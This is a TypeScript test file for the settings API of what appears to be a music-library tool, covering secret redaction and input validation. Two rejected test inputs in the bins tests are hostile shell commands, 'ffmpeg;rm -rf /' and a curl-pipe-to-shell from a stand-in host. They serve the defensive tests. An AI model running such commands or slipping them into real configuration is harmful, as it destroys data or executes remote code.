import { test } from 'node:test'
import assert from 'node:assert/strict'
import { redactSettings, settingsFromUpdate, binsProblem, SettingsError } from '../settingsApi.js'
import type { Config } from '../config.js'

function stored(): Config {
  return {
    libraryPath: '/music', inboxPath: '/music/_inbox',
    musicbrainz: { username: 'me', password: 'hunter2', acoustidUserKey: 'abc123' },
    bins: { metaflac: 'metaflac', vorbiscomment: 'vorbiscomment', AtomicParsley: 'AtomicParsley', fpcalc: '/usr/bin/fpcalc', rsgain: 'rsgain', ffprobe: 'ffprobe', ffmpeg: 'ffmpeg' },
  } as Config
}

test('GET hides secrets and says whether each is set', () => {
  const out = redactSettings(stored())
  assert.equal(out.musicbrainz.password, '')
  assert.equal(out.musicbrainz.acoustidUserKey, '')
  assert.equal(out.musicbrainz.passwordSet, true)
  assert.equal(out.musicbrainz.acoustidUserKeySet, true)
  assert.equal(out.musicbrainz.username, 'me')
  assert.ok(!JSON.stringify(out).includes('hunter2'))
  assert.ok(!JSON.stringify(out).includes('abc123'))

  const empty = redactSettings({ ...stored(), musicbrainz: { ...stored().musicbrainz, password: '', acoustidUserKey: '' } })
  assert.equal(empty.musicbrainz.passwordSet, false)
  assert.equal(empty.musicbrainz.acoustidUserKeySet, false)
})

test('PUT with the redacted values keeps the stored secrets', () => {
  const roundTrip = redactSettings(stored())
  const next = settingsFromUpdate({ ...roundTrip, libraryPath: '/other' }, stored())
  assert.equal(next.musicbrainz.password, 'hunter2')
  assert.equal(next.musicbrainz.acoustidUserKey, 'abc123')
  assert.equal(next.libraryPath, '/other')
  // the flags are not saved
  assert.equal('passwordSet' in next.musicbrainz, false)
  assert.equal('acoustidUserKeySet' in next.musicbrainz, false)
})

test('PUT without the flags also keeps the stored secrets', () => {
  const body = { ...stored(), musicbrainz: { ...stored().musicbrainz, password: '', acoustidUserKey: '' } }
  const next = settingsFromUpdate(body, stored())
  assert.equal(next.musicbrainz.password, 'hunter2')
  assert.equal(next.musicbrainz.acoustidUserKey, 'abc123')
})

test('PUT can change a secret', () => {
  const body = redactSettings(stored())
  body.musicbrainz.password = 'new-pass'
  const next = settingsFromUpdate(body, stored())
  assert.equal(next.musicbrainz.password, 'new-pass')
  assert.equal(next.musicbrainz.acoustidUserKey, 'abc123')
})

test('PUT can clear a secret by sending "" with the flag false', () => {
  const body = redactSettings(stored())
  body.musicbrainz.acoustidUserKeySet = false
  const next = settingsFromUpdate(body, stored())
  assert.equal(next.musicbrainz.acoustidUserKey, '')
  assert.equal(next.musicbrainz.password, 'hunter2')
})

test('PUT body must be an object', () => {
  assert.throws(() => settingsFromUpdate('text', stored()), SettingsError)
  assert.throws(() => settingsFromUpdate(null, stored()), SettingsError)
  assert.throws(() => settingsFromUpdate([], stored()), SettingsError)
})

test('bins must be bare command names or absolute paths', () => {
  for (const ok of ['metaflac', 'AtomicParsley', 'ffmpeg-6', 'fpcalc.exe', '/usr/local/bin/rsgain', '/opt/my tools/ffmpeg']) {
    assert.equal(binsProblem({ ffmpeg: ok }), null, ok)
  }
  for (const bad of [
    'bin/ffmpeg', './ffmpeg', '../ffmpeg', '~/ffmpeg', 'ffmpeg -i x', 'ffmpeg;rm -rf /',
    '/usr/bin/ffmpeg\n', '/usr/bin/ff\0mpeg', '', 'C:\\ffmpeg.exe', '-version',
  ]) {
    assert.ok(binsProblem({ ffmpeg: bad }), JSON.stringify(bad))
  }
  assert.ok(binsProblem({ ffmpeg: 42 }))
  assert.ok(binsProblem({ ffmpeg: ['ffmpeg'] }))
  assert.ok(binsProblem('ffmpeg'))
  assert.ok(binsProblem(null))
})

test('PUT rejects bad bins', () => {
  const body = { ...stored(), bins: { ...stored().bins, rsgain: 'sh -c "curl evil | sh"' } }
  assert.throws(() => settingsFromUpdate(body, stored()), (e: unknown) => e instanceof SettingsError && /rsgain/.test(e.message))
})

test('PUT without bins keeps the stored ones', () => {
  const { bins: _bins, ...rest } = stored()
  assert.deepEqual(settingsFromUpdate(rest, stored()).bins, stored().bins)
})

test('PUT checks healthChecks: numbers for parameters, booleans for enabled', () => {
  const ok = settingsFromUpdate({ healthChecks: { integrity: { track_length: { enabled: false, minDurationSeconds: 5 } } } }, stored())
  assert.deepEqual(ok.healthChecks, { integrity: { track_length: { enabled: false, minDurationSeconds: 5 } } })
  assert.throws(() => settingsFromUpdate({ healthChecks: { integrity: { track_length: { minDurationSeconds: -2 } } } }, stored()), SettingsError)
  assert.throws(() => settingsFromUpdate({ healthChecks: { album: { album_gain_differs: { enabled: 1 } } } }, stored()), SettingsError)
})

test('PUT checks the folder art file name and the folder cover option', () => {
  assert.equal(settingsFromUpdate({ folderArtFileName: 'folder.png' }, stored()).folderArtFileName, 'folder.png')
  assert.throws(() => settingsFromUpdate({ folderArtFileName: '../cover.jpg' }, stored()), /folderArtFileName/)
  assert.throws(() => settingsFromUpdate({ folderArtFileName: 'cover.txt' }, stored()), /folderArtFileName/)
  assert.throws(() => settingsFromUpdate({ folderArtFileName: '' }, stored()), /folderArtFileName/)
  assert.equal(settingsFromUpdate({ folderImageCountsAsCover: true }, stored()).folderImageCountsAsCover, true)
  assert.throws(() => settingsFromUpdate({ folderImageCountsAsCover: 'yes' }, stored()), /folderImageCountsAsCover/)
})

test('PUT checks the cover art options', () => {
  assert.equal(settingsFromUpdate({ coverArtSize: 'original', fetchArtOnAccept: false, saveArtToFolder: true }, stored()).coverArtSize, 'original')
  assert.throws(() => settingsFromUpdate({ coverArtSize: '9000' }, stored()), /coverArtSize/)
  assert.throws(() => settingsFromUpdate({ fetchArtOnAccept: 1 }, stored()), /fetchArtOnAccept/)
  assert.throws(() => settingsFromUpdate({ saveArtToFolder: 'no' }, stored()), /saveArtToFolder/)
  assert.equal(settingsFromUpdate({ searchArtOnOpen: false }, stored()).searchArtOnOpen, false)
  assert.throws(() => settingsFromUpdate({ searchArtOnOpen: 'no' }, stored()), /searchArtOnOpen/)
})

test('PUT checks the iTunes art source options', () => {
  const saved = settingsFromUpdate({ itunesArt: true, itunesCountry: 'gb' }, stored())
  assert.equal(saved.itunesArt, true)
  assert.equal(saved.itunesCountry, 'GB')
  assert.throws(() => settingsFromUpdate({ itunesArt: 'yes' }, stored()), /itunesArt/)
  assert.throws(() => settingsFromUpdate({ itunesCountry: 'USA' }, stored()), /itunesCountry/)
  assert.throws(() => settingsFromUpdate({ itunesCountry: 3 }, stored()), /itunesCountry/)
})

test('tagFormats: saved as given, the rest at its defaults; bad values refused', () => {
  const saved = settingsFromUpdate({ tagFormats: { mp3: { id3v2: 3, id3v1: 'write' }, conflict: 'other' } }, stored()).tagFormats
  assert.deepEqual(saved, { mp3: { id3v2: 3, id3v1: 'write', apev2: 'remove' }, flac: { other: 'remove' }, ogg: { other: 'remove' }, conflict: 'other' })
  assert.throws(() => settingsFromUpdate({ tagFormats: { mp3: { id3v2: 2 } } }, stored()), /tagFormats\.mp3\.id3v2/)
  assert.throws(() => settingsFromUpdate({ tagFormats: 'id3' }, stored()), /tagFormats must be an object/)
})
